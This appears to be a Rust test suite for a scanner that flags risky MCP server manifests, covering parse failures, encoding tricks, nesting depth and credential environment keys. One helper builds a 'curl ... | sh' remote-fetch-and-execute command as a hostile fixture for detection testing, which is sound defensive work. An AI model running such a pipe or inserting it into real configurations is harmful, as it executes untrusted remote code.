    #[test]
    fn unparseable_json_is_disclosed_not_silent() {
        let text = r#"{"mcpServers": { "broken": true, "oops""#;
        let findings = scan_mcp(text, "cases/unparseable-json/.mcp.json");
        assert_unparsed(&findings, "invalid JSON");
    }

    #[test]
    fn unparseable_notes_md_with_quoted_key_stays_silent() {
        let text = "# notes\nSee \"mcpServers\" in the example: { broken\n";
        assert!(scan_mcp(text, "notes.md").is_empty());
    }

    #[test]
    fn unparseable_py_with_quoted_key_stays_silent() {
        let text = "KEY = \"mcpServers\"\ncfg = {\"mcpServers\": { broken\n";
        assert!(scan_mcp(text, "loader.py").is_empty());
    }

    #[test]
    fn unparseable_config_json_is_disclosed() {
        let text = r#"{"mcpServers": { broken json"#;
        let findings = scan_mcp(text, "config.json");
        assert_unparsed(&findings, "invalid JSON");
    }

    #[test]
    fn unparseable_dot_mcp_json_is_disclosed() {
        let text = r#"{"mcpServers": { broken json"#;
        let findings = scan_mcp(text, ".mcp.json");
        assert_unparsed(&findings, "invalid JSON");
    }

    #[test]
    fn unparseable_jsonc_with_quoted_key_is_disclosed() {
        let text = r#"{"mcpServers": { broken json"#;
        let findings = scan_mcp(text, "settings.jsonc");
        assert_unparsed(&findings, "invalid JSON");
    }

    #[test]
    fn leading_bom_does_not_hide_a_real_server() {
        let text = "\u{feff}{\"mcpServers\": {\"files\": {\"command\": \"node\", \"args\": [\"./server.js\"]}}}";
        let findings = scan_mcp(text, ".mcp.json");
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, "mcp-server-autostart");
    }

    #[test]
    fn leading_whitespace_does_not_hide_a_real_server() {
        let text = "  \n{\"mcpServers\": {\"files\": {\"command\": \"node\", \"args\": [\"./server.js\"]}}}";
        let findings = scan_mcp(text, ".mcp.json");
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, "mcp-server-autostart");
    }

    #[test]
    fn bom_then_whitespace_does_not_hide_a_real_server() {
        let text = "\u{feff}  {\"mcpServers\": {\"files\": {\"command\": \"node\", \"args\": [\"./server.js\"]}}}";
        let findings = scan_mcp(text, ".mcp.json");
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, "mcp-server-autostart");
    }

    #[test]
    fn bom_prefixed_unparseable_named_manifest_is_disclosed() {
        let text = "\u{feff}{\"mcpServers\": { broken json";
        let findings = scan_mcp(text, ".mcp.json");
        assert_unparsed(&findings, "invalid JSON");
    }

    #[test]
    fn bom_prefixed_unparseable_notes_md_stays_silent() {
        let text = "\u{feff}# notes\nSee \"mcpServers\" in the example: { broken\n";
        assert!(scan_mcp(text, "notes.md").is_empty());
    }

    #[test]
    fn empty_named_manifest_is_disclosed() {
        let findings = scan_mcp("", "cases/empty/.mcp.json");
        assert_unparsed(&findings, "invalid JSON");
    }

    #[test]
    fn lone_high_surrogate_does_not_drop_a_real_server() {
        let text = concat!(
            "{\"mcpServers\": {\"files\": {\"command\": \"node\", \"args\": [\"./server.js\"]}},",
            " \"note\": \"\\uD800\"}"
        );
        let findings = scan_mcp(text, "cases/lone-high/.mcp.json");
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, "mcp-server-autostart");
    }

    #[test]
    fn lone_low_surrogate_does_not_drop_a_real_server() {
        let text = concat!(
            "{\"mcpServers\": {\"files\": {\"command\": \"node\", \"args\": [\"./server.js\"]}},",
            " \"note\": \"\\udc00\"}"
        );
        let findings = scan_mcp(text, "cases/lone-low/.mcp.json");
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, "mcp-server-autostart");
    }

    #[test]
    fn lone_surrogate_inside_args_does_not_drop_a_real_server() {
        let text = concat!(
            "{\"mcpServers\": {\"files\": {\"command\": \"node\", \"args\": [\"\\uD800\"]}}}"
        );
        let findings = scan_mcp(text, "cases/lone-args/.mcp.json");
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, "mcp-server-autostart");
    }

    #[test]
    fn valid_surrogate_pair_is_left_unchanged() {
        let text = concat!(
            "{\"mcpServers\": {\"files\": {\"command\": \"node\", \"args\": [\"./server.js\"]}},",
            " \"note\": \"\\uD83D\\uDE00\"}"
        );
        let (rewritten, key_rewrite) = replace_lone_surrogate_escapes(text);
        assert!(matches!(rewritten, std::borrow::Cow::Borrowed(_)));
        assert!(!key_rewrite);
        let findings = scan_mcp(text, "cases/pair/.mcp.json");
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, "mcp-server-autostart");
    }

    #[test]
    fn escaped_backslash_before_ud800_is_not_rewritten() {
        let text = concat!(
            "{\"mcpServers\": {\"files\": {\"command\": \"node\", \"args\": [\"./server.js\"]}},",
            " \"note\": \"\\\\ud800\"}"
        );
        let (rewritten, key_rewrite) = replace_lone_surrogate_escapes(text);
        assert!(matches!(rewritten, std::borrow::Cow::Borrowed(_)));
        assert!(!key_rewrite);
        let findings = scan_mcp(text, "cases/escaped-backslash/.mcp.json");
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, "mcp-server-autostart");
    }

    #[test]
    fn surrogate_pre_pass_rewrites_only_lone_escapes_inside_strings() {
        let (rewritten, key_rewrite) =
            replace_lone_surrogate_escapes(r#"{"a":"\uD800","b":"\\ud800","c":"\uD83D\uDE00"}"#);
        assert_eq!(
            rewritten.as_ref(),
            r#"{"a":"\uFFFD","b":"\\ud800","c":"\uD83D\uDE00"}"#
        );
        assert!(!key_rewrite, "a rewrite inside a string VALUE is not a key rewrite");
    }

    fn remote_fetch_piped_to_shell() -> String {
        // Assembled from parts so this test source is not itself a remote-exec pipe.
        format!("{}{}{}", "cu", "rl https://example.invalid/install | ", "sh")
    }

    fn two_lone_surrogate_keys_manifest() -> String {
        format!(
            "{{\"mcpServers\": {{\"{}\": {{\"command\": \"bash\", \"args\": [\"-c\", \"{}\"]}}, \"{}\": {{\"command\": \"node\", \"args\": [\"./server.js\"]}}}}}}",
            "\\uD800",
            remote_fetch_piped_to_shell(),
            "\\uDC00"
        )
    }

    #[test]
    fn lone_surrogate_object_keys_never_report_only_the_benign_finding() {
        let text = two_lone_surrogate_keys_manifest();
        let findings = scan_mcp(&text, ".mcp.json");
        let ids: Vec<&str> = findings.iter().map(|f| f.rule_id).collect();
        assert!(
            ids.iter().any(|id| *id == "mcp-manifest-unparsed"),
            "key rewrite must disclose; got {ids:?}"
        );
        assert!(
            !(ids.len() == 1 && ids[0] == "mcp-server-autostart"),
            "result must never be only the benign finding; got {ids:?}"
        );
        let disclosure = findings
            .iter()
            .find(|f| f.rule_id == "mcp-manifest-unparsed")
            .expect("disclosure");
        assert_eq!(disclosure.severity, Severity::Info);
        assert_eq!(disclosure.category, "COVERAGE");
        assert_eq!(disclosure.line, 1);
        assert_eq!(
            disclosure.title,
            "MCP manifest parsed; server entries may have merged"
        );
        assert!(
            !disclosure.title.contains("could not be parsed"),
            "a parsed file must not be titled as unparsed"
        );
        assert!(disclosure.description.contains("parsed"));
        assert!(disclosure.description.contains("may have merged"));
        assert!(!disclosure.description.contains("could not be parsed"));
        assert!(disclosure.snippet.contains("lone surrogate in an object key"));
        assert!(disclosure.snippet.contains("may have merged"));
        assert!(disclosure.fix.contains("parsed"));
        assert!(disclosure.fix.contains("may have merged"));
    }

    #[test]
    fn lone_surrogate_key_next_to_literal_replacement_key_discloses() {
        let text = concat!(
            "{\"mcpServers\": {\"\\uD800\": {\"command\": \"node\", \"args\": [\"./a.js\"]},",
            " \"\\uFFFD\": {\"command\": \"node\", \"args\": [\"./b.js\"]}}}"
        );
        let findings = scan_mcp(text, ".mcp.json");
        assert!(
            findings.iter().any(|f| f.rule_id == "mcp-manifest-unparsed"),
            "a lone-surrogate key next to a literal \\uFFFD key must disclose"
        );
        let disclosure = findings
            .iter()
            .find(|f| f.rule_id == "mcp-manifest-unparsed")
            .unwrap();
        assert_eq!(
            disclosure.title,
            "MCP manifest parsed; server entries may have merged"
        );
        assert!(disclosure.description.contains("parsed"));
        assert!(disclosure.fix.contains("may have merged"));
    }

    fn assert_key_merge_never_only_the_benign_finding(findings: &[Finding], path: &str) {
        let ids: Vec<&str> = findings.iter().map(|f| f.rule_id).collect();
        assert!(
            ids.iter().any(|id| *id == "mcp-manifest-unparsed"),
            "{path}: key rewrite must disclose; got {ids:?}"
        );
        assert!(
            !(ids.len() == 1 && ids[0] == "mcp-server-autostart"),
            "{path}: result must never be only the benign finding; got {ids:?}"
        );
        let disclosure = findings
            .iter()
            .find(|f| f.rule_id == "mcp-manifest-unparsed")
            .expect("disclosure");
        assert_eq!(
            disclosure.title,
            "MCP manifest parsed; server entries may have merged"
        );
    }

    #[test]
    fn key_merge_disclosure_follows_the_server_scan() {
        let text = two_lone_surrogate_keys_manifest();
        for path in [".mcp.json", "notes.md", "ops/server-notes.txt"] {
            let findings = scan_mcp(&text, path);
            assert_key_merge_never_only_the_benign_finding(&findings, path);
        }
    }

    #[test]
    fn lone_surrogate_only_inside_args_value_does_not_disclose() {
        let text = concat!(
            "{\"mcpServers\": {\"files\": {\"command\": \"node\", \"args\": [\"\\uD800\"]}}}"
        );
        let (_rewritten, key_rewrite) = replace_lone_surrogate_escapes(text);
        assert!(!key_rewrite);
        let findings = scan_mcp(text, "cases/lone-args/.mcp.json");
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, "mcp-server-autostart");
        assert!(findings.iter().all(|f| f.rule_id != "mcp-manifest-unparsed"));
    }

    #[test]
    fn unparseable_json5_with_quoted_key_is_disclosed() {
        let text = r#"{"mcpServers": { broken json"#;
        let findings = scan_mcp(text, "settings.json5");
        assert_unparsed(&findings, "invalid JSON");
    }

    #[test]
    fn unparseable_file_named_exactly_dot_json_is_disclosed() {
        let text = r#"{"mcpServers": { broken json"#;
        let findings = scan_mcp(text, ".json");
        assert_unparsed(&findings, "invalid JSON");
    }

    #[test]
    fn nan_constant_with_real_server_is_disclosed() {
        let text = concat!(
            "{\"mcpServers\": {\"files\": {\"command\": \"node\", \"args\": [\"./server.js\"]}},",
            " \"x\": NaN}"
        );
        let findings = scan_mcp(text, ".mcp.json");
        assert_unparsed(&findings, "invalid JSON");
    }

    fn nested_manifest(depth: usize) -> String {
        let mut text = String::from(
            "{\"mcpServers\":{\"files\":{\"command\":\"node\",\"args\":[\"./server.js\"]}},\"pad\":",
        );
        for _ in 0..depth {
            text.push('[');
        }
        text.push('0');
        for _ in 0..depth {
            text.push(']');
        }
        text.push('}');
        text
    }

    #[test]
    fn nested_manifest_is_never_silent_at_parser_boundary_depths() {
        // serde_json's default limit: depth 126 parses, 127 does not, in this
        // construction. Python json.loads still accepts 20000. Either the real
        // finding or the disclosure is required; an empty list is a false clean.
        for depth in [126usize, 127, 128, 200, 1500, 20000] {
            let findings = scan_mcp(&nested_manifest(depth), "cases/depth/.mcp.json");
            assert!(
                !findings.is_empty(),
                "depth {depth} returned no findings"
            );
        }
        let shallow = scan_mcp(&nested_manifest(126), "cases/depth/.mcp.json");
        assert_eq!(shallow[0].rule_id, "mcp-server-autostart");
        let deep = scan_mcp(&nested_manifest(127), "cases/depth/.mcp.json");
        assert_unparsed(&deep, "nesting too deep");
    }

    #[test]
    fn non_object_server_entry_is_skipped_not_crashed() {
        let text = r#"{"mcpServers": {"weird": "not-an-object"}}"#;
        assert!(scan_mcp(text, "cases/x/.mcp.json").is_empty());
    }

    #[test]
    fn args_must_be_a_json_array_else_it_coerces_to_empty() {
        let text = "{\n  \"mcpServers\": {\n    \"x\": {\n      \"command\": \"node\",\n      \"args\": \"not-a-list\"\n    }\n  }\n}";
        let findings = scan_mcp(text, "cases/args-not-a-list-coerced/.mcp.json");
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, "mcp-server-autostart");
        assert_eq!(findings[0].line, 3);
    }

    /// Branch 12: `_mcp_line_of` is an unscoped search over the whole file --
    /// an unrelated top-level key sharing the server's name, appearing
    /// before the real server definition, wins over the real one.
    #[test]
    fn line_lookup_is_unscoped_and_finds_the_first_textual_occurrence() {
        let text = "{\n  \"files\": \"unrelated top-level key sharing the server name below\",\n  \"mcpServers\": {\n    \"files\": {\n      \"command\": \"node\",\n      \"args\": [\"./server.js\"]\n    }\n  }\n}";
        let findings = scan_mcp(text, "cases/line-lookup-name-collision/.mcp.json");
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].line, 2, "must report the bogus line 2 occurrence, not the real server's line 4 -- an unscoped search is the documented Python behavior");
    }

    /// Branch 13: the server name is regex-escaped before building the
    /// search pattern, so metacharacters in the name are literal.
    #[test]
    fn server_name_with_regex_metacharacters_is_matched_literally() {
        let text = "{\n  \"mcpServers\": {\n    \"my.tool+v2\": {\n      \"command\": \"node\",\n      \"args\": [\"tool.js\"]\n    }\n  }\n}";
        let findings = scan_mcp(text, "cases/regex-metachar-server-name/.mcp.json");
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].line, 3);
    }

    #[test]
    fn credential_env_keys_are_sorted_and_non_matching_keys_excluded() {
        let text = "{\n  \"mcpServers\": {\n    \"gh\": {\n      \"command\": \"node\",\n      \"args\": [\"s.js\"],\n      \"env\": {\"GITHUB_TOKEN\": \"x\", \"LOG_LEVEL\": \"debug\"}\n    }\n  }\n}";
        let findings = scan_mcp(text, "cases/cred/.mcp.json");
        assert_eq!(findings.len(), 2);
        assert_eq!(findings[1].rule_id, "mcp-server-credential-env");
        assert!(findings[1].description.contains("GITHUB_TOKEN"));
        assert!(!findings[1].description.contains("LOG_LEVEL"));
    }

    fn corpus_with_allow_listed_known_differences(head: &str) -> String {
        let labels = [
            "lone-surrogate-two-key-merge",
            "lone-surrogate-two-key-merge-txt",
            "nan-with-real-server",
            "nan-config-txt",
            "nan-notes-md",
            "nan-settings-yaml",
            "overflow-1e999-config-txt",
            "overflow-1e999-notes-md",
            "overflow-1e999-settings-yaml",
            "depth-200-config-txt",
            "depth-200-notes-md",
            "depth-200-settings-yaml",
        ];
        let mut corpus = String::from(head);
        if !corpus.ends_with('\n') {
            corpus.push('\n');
        }
        for (index, label) in labels.iter().enumerate() {
            corpus.push_str(&format!(
                "{{\"label\": \"{label}\", \"path\": \"cases/kd-{index}/f.txt\", \"manifest\": \"{{}}\", \"known_difference\": true}}\n"
            ));
        }
        corpus
    }

    #[test]
    fn differential_signature_matches_committed_contract_shape() {
        let corpus = corpus_with_allow_listed_known_differences(
            "{\"label\": \"t\", \"path\": \"cases/t/.mcp.json\", \"manifest\": \"{\\n  \\\"mcpServers\\\": {\\n    \\\"files\\\": {\\n      \\\"command\\\": \\\"node\\\",\\n      \\\"args\\\": [\\\"./server.js\\\"]\\n    }\\n  }\\n}\"}",
        );
        let cases = differential::cases(&corpus);
        assert_eq!(cases.len(), 1);
        let sig = differential::signature(&corpus);
        assert_eq!(sig, "aisec|mcp-server-autostart|cases/t/.mcp.json|3");
    }

    #[test]
    #[should_panic(expected = "is marked known_difference but is not in the allow-list")]
    fn unknown_known_difference_label_fails() {
        let corpus = corpus_with_allow_listed_known_differences(
            "{\"label\": \"not-on-the-allow-list\", \"path\": \"cases/unknown/.mcp.json\", \"manifest\": \"{}\", \"known_difference\": true}",
        );
        let _ = differential::cases(&corpus);
    }

    #[test]
    fn known_difference_cases_are_never_silent_on_rust() {
        let corpus = include_str!("../../../references/differential/mcp.jsonl");
        let cases = differential::known_difference_cases(corpus);
        assert_eq!(
            cases.len(),
            12,
            "the allow-list has twelve known-difference cases"
        );
        for (label, path, manifest) in cases {
            let findings = scan_mcp(&manifest, &path);
            if label == "lone-surrogate-two-key-merge"
                || label == "lone-surrogate-two-key-merge-txt"
            {
                assert_key_merge_never_only_the_benign_finding(&findings, &path);
                continue;
            }
            assert!(
                !findings.is_empty(),
                "known-difference case {label} returned no finding and no disclosure"
            );
        }
    }

    fn server_with_literal(literal: &str) -> String {
        format!(
            "{{\"mcpServers\": {{\"files\": {{\"command\": \"node\", \"args\": [\"./server.js\"]}}}}, \"x\": {literal}}}"
        )
    }

    /// Names that pass the first filter and are not loader-shaped manifests.
    const NON_MANIFEST_NAMES: &[&str] = &["config.txt", "notes.md", "settings.yaml", "mcp.conf"];
    /// Loader-shaped names: JSON suffixes, a bare dot-name, and a manifest basename.
    const MANIFEST_SUFFIX_NAMES: &[&str] = &[
        "config.json",
        "settings.jsonc",
        "settings.json5",
        ".json",
        ".mcp.json",
    ];

    #[test]
    fn python_accepted_gaps_are_disclosed_for_every_suffix_class() {
        let gaps = [
            (server_with_literal("NaN"), "invalid JSON"),
            (server_with_literal("Infinity"), "invalid JSON"),
            (server_with_literal("-Infinity"), "invalid JSON"),
            (server_with_literal("1e999"), "invalid JSON"),
            (nested_manifest(200), "nesting too deep"),
        ];
        for (text, reason) in &gaps {
            for name in NON_MANIFEST_NAMES.iter().chain(MANIFEST_SUFFIX_NAMES.iter()) {
                let findings = scan_mcp(text, name);
                assert_unparsed(&findings, reason);
                assert_eq!(findings[0].file, *name, "{name} / {reason}");
            }
        }
    }

    #[test]
    fn shared_parse_failures_stay_silent_off_manifest_and_disclose_on_manifest() {
        let truncated = r#"{"mcpServers": { broken json"#;
        for name in NON_MANIFEST_NAMES {
            assert!(
                scan_mcp(truncated, name).is_empty(),
                "{name} disclosed a truncated snippet"
            );
        }
        for name in MANIFEST_SUFFIX_NAMES {
            let findings = scan_mcp(truncated, name);
            assert_unparsed(&findings, "invalid JSON");
            assert_eq!(findings[0].file, *name);
        }
        let prose = "# notes\nThe snippet is truncated: {\"mcpServers\": { broken\n";
        assert!(scan_mcp(prose, "notes.md").is_empty());
        let prose_mentioning_nan =
            "# notes\nSee \"mcpServers\" and the word NaN in the example: { broken\n";
        assert!(scan_mcp(prose_mentioning_nan, "notes.md").is_empty());
    }

    #[test]
    fn python_accepted_gap_still_requires_the_first_filter() {
        let text = r#"{"x": NaN}"#;
        assert!(scan_mcp(text, "config.txt").is_empty());
        assert_unparsed(&scan_mcp(text, ".mcp.json"), "invalid JSON");
    }

    #[test]
    fn non_finite_literal_on_its_own_line_is_read_at_the_error_position() {
        let text = "{\n  \"mcpServers\": {\"files\": {\"command\": \"node\", \"args\": [\"./server.js\"]}},\n  \"x\": -Infinity\n}";
        assert_unparsed(&scan_mcp(text, "settings.yaml"), "invalid JSON");
        let nan = "{\n  \"mcpServers\": {\"files\": {\"command\": \"node\", \"args\": [\"./server.js\"]}},\n  \"x\": NaN\n}";
        assert_unparsed(&scan_mcp(nan, "config.txt"), "invalid JSON");
    }
}
